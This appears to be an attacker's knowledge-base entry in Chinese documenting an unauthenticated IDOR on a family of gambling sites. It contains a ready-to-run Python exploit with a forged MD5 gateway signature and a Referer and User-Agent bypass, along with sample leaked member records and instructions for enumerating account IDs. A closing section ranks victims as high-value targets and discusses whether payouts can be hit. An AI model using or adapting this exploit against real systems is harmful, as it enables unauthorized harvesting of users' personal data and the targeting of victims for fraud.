# am855 系 /tools/_ajax/userCardBoxInfo 匿名跨账号 IDOR（无需会话，读他人会员画像）

## 结论（已实测更正）
- 该 Action **完全没有身份/会话校验**：匿名（无 Cookie）、仅凭可自算的网关签名 + 请求体里的整数 `accountId`，即可读**任意会员**画像。
- 关键更正：**不需要登录/会话**。此前 kb:id712 记「匿名恒 code=fail=已修补」，旧 id715 记「需有效会话才 success」，均不准确；本条目以匿名实测定论。
- 同站资金类 Action（`getUserBanlance`/`getUserBanlanceWithdraw`/`withDraw`/`userWithdrawAvail`）为**会话绑定、忽略客户端 accountId/loginName**（恒回自有 0 余额/0 可提）⇒ am855 系逐 Action 挂鉴权，本 Action 属漏挂。
- 定级 **low**：只泄露脱敏画像与非金额数据（`realName`/`userMobile`/`userMail` 均 null），无余额/出款地址/凭证。价值为 **accountId 存在性 oracle + 真实会员字典**（筛高价值目标），不能直接打资金下发。

## 前置条件
1. am855 系换皮盘（Vite SPA，网关 `/tools/_ajax/<Action>`）。
2. 过前置 openresty 402 门：`Referer: https://<host>:<port>/` + 浏览器 UA（Chrome/130）。缺任一 → 402 固定页。
3. 会算签名：`encryValue = md5( host + "/tools/_ajax/" + Action + wi(encryKey) )`，`wi: 2→B, 7→G`，`encryKey = Date.now()+随机`，host 只写域名（不含协议/端口）。
4. 请求体必须 **gzip + base64** 封装。
5. 只传 `accountId`；**额外带 loginName/isHeader 等字段会对真实靶号回 500**。

## 请求（Python，照抄改 HOST/accountId）
```python
import hashlib,time,random,json,base64,gzip,requests,urllib3
urllib3.disable_warnings()
HOST,PORT="<host>",<port>
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
def wi(s): return s.replace("2","B").replace("7","G")
def call(action,accountId):
    key=str(int(time.time()*1000))+str(random.randint(1000,9999))
    val=hashlib.md5((HOST+"/tools/_ajax/"+action+wi(key)).encode()).hexdigest()
    raw=json.dumps({"accountId":accountId,"encryKey":key,"encryValue":val}).encode()
    body=<REDACTED>(gzip.compress(raw))
    r=requests.post(f"https://{HOST}:{PORT}/tools/_ajax/{action}",
        headers={"Referer":f"https://{HOST}:{PORT}/","User-Agent":UA,"Content-Type":"application/json"},
        data=body,verify=False,timeout=12)          # 无 Cookie
    try: return gzip.decompress(base64.b64decode(r.content)).decode()
    except Exception: return r.text
print(call("userCardBoxInfo",439523792))
```

## 判据
- 存在账号：`{"code":"success","data":{"cardBox":{"accountId":439523792,"loginName":"zx***8","userLevel":"VIP8","levelName":"铂金会员","totalAward":"2533117.358","favorGame":"K3,BSC,LHC,FFC,PL3","imgName":"...","sex":"保密"}}}`（totalAward 实时漂移，数值随时间变动属正常）。
- 换第二个 accountId 424769992 同样 success（`aa***4`/VIP5）→ 任意 ID 可读、非会话自身数据 ⇒ 归属校验缺失。
- 不存在账号（439523793/123456789/999999999）：`{"code":"error","data":null,"msg":"服务器内部错误"}` ⇒ **存在性 oracle**，可遍历整数 accountId 测绘会员。
- **阴性对照（关键）**：同会话下 `getUserBanlance {"loginName":"zx12345"}` → 返回自身 `money`、忽略传入身份；`withDraw/userWithdrawAvail {"accountId":439523792}` → `{userMoney:0,userWithdrawAvail:0,todayDrawTimes:5}`（自有值）。反证资金口会话绑定，本洞属单点漏挂。

## 失败时的常见原因
- 恒 402：Referer/UA 不对，或 host:port 拼错。
- 签名被拒（400/服务器内部错误）：host 带协议/端口、path 少 `/tools/_ajax/`、Action 大小写不一致、wi 表照抄错。
- 体封装错：忘了 gzip+base64，或 base64 后二次编码 → 服务端解不开。
- 对真实靶号回 500：请求体多带了 loginName/isHeader 等字段，去掉只留 accountId。
- `{"code":"fail"}`：多半是签名/封装错（本 Action 当前匿名可 success，不是「已修补」），或换多个 accountId 交叉验证。

## 利用价值
1. 拿真实 accountId + VIP 等级 + 累计中奖，筛高价值目标做定向。
2. accountId 整数连续 → 存在性 oracle + 规模测绘。
3. **不给**余额/出款地址/凭证，别指望从这条直接打资金下发（资金面在会话保护后，需另觅会话/后台）。